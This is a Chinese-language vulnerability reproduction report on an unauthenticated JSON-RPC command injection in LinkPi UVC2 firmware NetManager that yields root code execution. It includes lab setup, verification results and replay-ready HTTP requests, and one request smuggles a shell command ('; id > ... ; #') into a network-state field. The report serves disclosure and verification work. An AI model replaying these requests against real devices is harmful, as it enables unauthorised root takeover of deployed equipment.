# VULN-netmanager-rpc-cmd-injection —— LinkPi UVC2 20260930 NetManager JSON-RPC 未认证命令注入（`/RPC2 net.update` + `net.onNewEvent dhcpDone` → `system()` 拼接，root RCE）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi UVC2（HiSilicon SS524V100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:37f843b56b42c3fb6d0a7af0f2a8aadbc8c3d39522c2cb1f48b4d178d0dded91`）
- 组件：`/link/bin/NetManager`（JSON-RPC，nginx `/RPC2` 反代 127.0.0.1:6002）
- 根因：
  - nginx 把 `/RPC2` 反代到 127.0.0.1:6002 且无鉴权；NetManager 的 `net.update` 接受任意字段并让其成为当前网络状态。
  - `net.onNewEvent` 的 `dhcpDone` 事件触发时，NetManager 用 `system()` 把状态字段拼进 shell 命令（如对 gw 执行命令），未转义。
- 触发：未认证 `POST /RPC2 net.update` 写入带 `; <cmd> ;` 的 gw → `POST /RPC2 net.onNewEvent`（dhcpDone）→ root 执行。
- 可观察现象（实测）：
  - `net.update` 返回 `{"result":true}`；`net.getState` 显示 gw=`nmk_<hex>`。
  - `net.onNewEvent(dhcpDone)` 返回 `{"result":null}`；`GET /config/nm_8ad28a16.txt` 返回 `uid=0(root)`。
  - 容器内 `/proc/net/tcp` 显示非回环来源 192.168.65.1。
- 证据：`evidence/VULN-netmanager-rpc-cmd-injection.pcap`（412 帧，sha256 `c3e2396a057efaa5d4f3c725e685e2552d7388c7ce54b037f6adb5797bf1886e`）、`poc/VULN-netmanager-rpc-cmd-injection.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 前置条件：NetManager 必须运行（真机 `init.sh` 第 16 行无条件拉起；`app.sh` 的 `default_programs` 也含它）。
- 本实验容器内：镜像只起 php-fpm/nginx，用 docker exec 手工启动 `. /etc/profile; /qemu-arm-static /link/bin/NetManager > /tmp/netmgr.log 2>&1`；之后 `/RPC2` 反代到 127.0.0.1:6002。
- 不需要会话、Digest、任何 header/凭据；不需要设备重启。
- 不覆盖：其他 RPC 后端（`/RPC`→6001、`/RPC3`→6003、`/RPC4`→6004、`/RPC5`→7010、`/RPC6`→7020、`/RPC7`→7030、`/RPC8`→7040、`/RPC9`→7050）；NetManager 其它方法（`net.getState`/`net.scanWifi`/`net.setSimpleWifi`/`net.update` 以外）未逐个审。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-uvc2-20260930.zip`（234,659,211 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS524/rootfs/rootfs-uvc2-20260930.zip`）
  - zip sha256：`4b87471838dbfabb3fe110121da93c09e67f09630673f18e54aba3f4280986c5`
  - `rootfs.ext4`（Android sparse ext4，462,552,336 字节，磁盘 441.1 MiB；输出块 256000 × 4096 = 1000 MiB）
    sha256：`a1d4012ab9fea5a5e3f5f2ac5d69a23cd0e917e6ffc5999fb3b7eefbc21b7338`
  - sparse→raw（`sparse_to_raw.py`，Android sparse v1.0 解析）后 raw ext4（1,048,576,000 字节）
    sha256：`8bea1af6e6010836c43f6123a09b91efed25f5065dd573a261049b1a1e2dbc4a`
  - 解包：`debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，macOS 上 chown 被忽略，
    权限位保留；`var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取）
  - 文件核对（`diff -rq` 对比 ENC4S 20260930 的 ext4 rootfs）：整个 rootfs 仅以下文件不同 ——
    `link/config/{board,config,group,hardware}.json`、`link/config/default/{board,config,group,hardware}.json`、
    `link/config/fac`、`link/config/led/`（UVC2 有此目录，ENC4S 无）、
    `link/script/developer/.git/{index,logs/HEAD}`；
    `/link/webflex`（全部 PHP）、`/link/shell`、`/link/bin`、`/usr/nginx`、`/usr/php` **逐字节一致**
    → 既有 20 条 VULN 的根因原样存在（`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`）。
- **镜像**：`linkpi-uvc2:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:37f843b56b42c3fb6d0a7af0f2a8aadbc8c3d39522c2cb1f48b4d178d0dded91`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样内容；ARM32 二进制用 `qemu-arm-static` 运行；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动方式：`docker run -itdP <image>`（仅发布容器 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）
  - 厂商二进制与配置未改（与设备 `/link/shell/init/service.sh` 一致）：
    `/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `/usr/nginx/sbin/nginx -p /usr/nginx`；入口脚本导出 `LD_LIBRARY_PATH=/usr/qt/lib:/usr/local/lib:/usr/lib`。
  - 实测服务：nginx/1.22.1 + nginx-http-flv-module **1.2.4**（`/stat` XML
    `<nginx_http_flv_version>1.2.4</nginx_http_flv_version>`）、PHP/8.0.28（响应头）、php-fpm 以 root（`-R`）。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测
    `VERIFY_IMAGE: PASS`（/login.php -> HTTP 200，title LinkPi）。
- **与 ENC4S 20260930 的差异**（迁移对照用）：
  1. 芯片相同（SS524V100 / ARM32 EABI5），rootfs 布局相同（Android sparse ext4 1000 MiB）；
  2. 板级配置不同：`hardware.json` 的 `fac`/`model` 为 `UVC2`、`interfaceV` 为空（无 HDMI/SDI 视频输入口，
     `capability.encode.maxSize=4K`、`extraVo=VGA`）、`usb.name=["cam1","cam2"]`、
     `button` 键位 GPIO11_7/GPIO11_6/GPIO12_0、`gpio.name=gpio12_5` / `gpio.mux=bspmm 0x10FF0114 0x1001` /
     `gpio.index=101`（`gpio.type` 仍为 `sysfs`）；`board.json` 无 `interfaceV`、音频口为 HDMI-OUT/Line-In/Line-Out；
     `config.json` 为 10 条通道（2 条 `usb` cam1/cam2 + 4 条 `net` + `file`/`colorKey`/`image`/`mix`，35349 字节；
     ENC4S 为 45810 字节）；`group.json` 的 `type` 为 `UVC2`；UVC2 有 `/link/config/led/`（灯板配置）；
  3. BusyBox 同为 **v1.31.1**（`/bin/busybox` 与 ENC4S 二进制的 md5 相同 `066d45fa2b1af0e68f6b3cf1009264d3`）
     ——`tar` 拒绝 symlink 成员；
  4. `/link/bin/Monitor` 与 ENC4S 同构建（`RPC::initRPC` 只注册 `remote` 对象，
     `JsonRPCServer::call` 的空指针解引用路径仍在，见 `VULN-jsonrpc-null-deref-dos`）；
  5. 其余 daemon 集合与 ENC4S 一致（Encoder/NetManager/PortCtrl/mqtt/PTZ/Monitor/OLED/Logger/sls/frpc/rtc/Scriptor）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh`/`app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无镜像改动；用 docker exec 手工启动 NetManager。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_uvc2_20260930 linkpi-uvc2:20260930
PORT=$(docker port linkpi_uvc2_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec -d linkpi_uvc2_20260930 /hostbin/busybox sh -c '. /etc/profile; /qemu-arm-static /link/bin/NetManager > /tmp/netmgr.log 2>&1'
# 等 /RPC2 net.getState 返回 200 后再运行 PoC
bash $KIT/scripts/repro-verify.sh poc/VULN-netmanager-rpc-cmd-injection.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-netmanager-rpc-cmd-injection \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /config/nm_2379a66a.txt` | 404 | 153 |
| 30 | `POST /RPC2` | 200 | 58 |
| 44 | `POST /RPC2` | 200 | 3424 |
| 58 | `POST /RPC2` | 200 | 3424 |
| 72 | `POST /RPC2` | 200 | 3424 |
| 87 | `POST /RPC2` | 200 | 3424 |
| 101 | `POST /RPC2` | 200 | 3424 |
| 114 | `POST /RPC2` | 200 | 3424 |
| 128 | `POST /RPC2` | 200 | 3424 |
| 142 | `POST /RPC2` | 200 | 3424 |
| 156 | `POST /RPC2` | 200 | 3424 |
| 171 | `POST /RPC2` | 200 | 3424 |
| 184 | `POST /RPC2` | 200 | 3424 |
| 198 | `POST /RPC2` | 200 | 3424 |
| 212 | `POST /RPC2` | 200 | 3424 |
| 226 | `POST /RPC2` | 200 | 3424 |
| 240 | `POST /RPC2` | 200 | 3424 |
| 254 | `POST /RPC2` | 200 | 3424 |
| 268 | `POST /RPC2` | 200 | 3424 |
| 282 | `POST /RPC2` | 200 | 3424 |
| 296 | `POST /RPC2` | 200 | 3424 |
| 310 | `POST /RPC2` | 200 | 3424 |
| 324 | `POST /RPC2` | 200 | 3433 |
| 339 | `POST /RPC2` | 200 | 58 |
| 351 | `GET /config/nm_2379a66a.txt` | 200 | 39 |
| 364 | `POST /RPC2` | 200 | 58 |
| 378 | `POST /RPC2` | 200 | 3433 |
| 392 | `POST /RPC2` | 200 | 58 |
| 405 | `GET /config/nm_src_a81b4c7b.txt` | 200 | 6750 |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：`GET /dashboard.php` → 302

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-e06f6b52294547443d95f865
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=86dc0420a0b5957d7ee2b27221a648d3; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /config/nm_<hex>.txt` → 404

```http
GET /config/nm_2379a66a.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-e06f6b52294547443d95f865
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html

<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：触发 A：未认证 `POST /RPC2` `net.update`，state JSON 的 `interface.*.ip` 拼 `; id > /link/config/nm_<hex>.txt`

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 179
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-e06f6b52294547443d95f865
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.update", "params": ["{\"gw\": \"nmk_af97ed\", \"interface\": {\"nmk_af97ed\": {\"ip\": \"A; id > /link/config/nm_2379a66a.txt; #\"}}}"]}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": true
}
```

### 第 4 步：触发 B：`POST /RPC2` `net.onNewEvent`（`["dhcpDone", "x"]`）→ NetManager 对事件参数 `system()`

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 84
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-e06f6b52294547443d95f865
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.onNewEvent", "params": ["dhcpDone", "x"]}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": null
}
```

### 第 5 步：读回：`GET /config/nm_<hex>.txt` → `uid=0(root)`

```http
GET /config/nm_2379a66a.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-e06f6b52294547443d95f865
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0(root) groups=0(root)
```

### 第 6 步：来源：`GET /config/nm_src_<hex>.txt`

```http
GET /config/nm_src_a81b4c7b.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-e06f6b52294547443d95f865
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   8: 0100007F:C7F2 0100007F:1772 01 00000000:00000000 00:00000000 00000000     0        0 454089987 2 000000006f6fad87 20 0 0 10 -1
  17: 150011AC:0050 0141A8C0:75A6 01 00000000:00000000 00:00000000 00000000     0        0…
```

## 5. 判定依据（证据）

- `evidence/VULN-netmanager-rpc-cmd-injection.pcap`：**412 帧**；sha256 `c3e2396a057efaa5d4f3c725e685e2552d7388c7ce54b037f6adb5797bf1886e`
- nonce：`RV-e06f6b52294547443d95f865`（MANIFEST 同名；PCAP 原始字节出现 **30** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57657`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php redirects to login (session gate exists): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /config/nm_2379a66a.txt is 404 before trigger: HTTP 404` |
| PASS | `trigger: POST /RPC2 net.update accepted unauthenticated: HTTP 200 body[:120]='{\n    "id": 1,\n    "jsonrpc": "2.0",\n    "result": true\n}\n'` |
| PASS | `trigger: net.getState() shows the attacker state as current gw: gw='nmk_af97ed' (expected 'nmk_af97ed')` |
| PASS | `trigger: POST /RPC2 net.onNewEvent(dhcpDone) accepted unauthenticated: HTTP 200 body[:120]='{\n    "id": 1,\n    "jsonrpc": "2.0",\n    "result": null\n}\n'` |
| PASS | `readback: GET /config/nm_2379a66a.txt shows command output as root: HTTP 200 body='uid=0(root) gid=0(root) groups=0(root)'` |
| PASS | `source: request arrives from non-loopback client (container /proc/net/tcp): HTTP 200/200 established on :80 -> [('172.17.0.21', 80, '192.168.65.1', 30118)]` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- NetManager 其余 RPC 方法。
- 其他 RPC 后端。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-netmanager-rpc-cmd-injection.md`
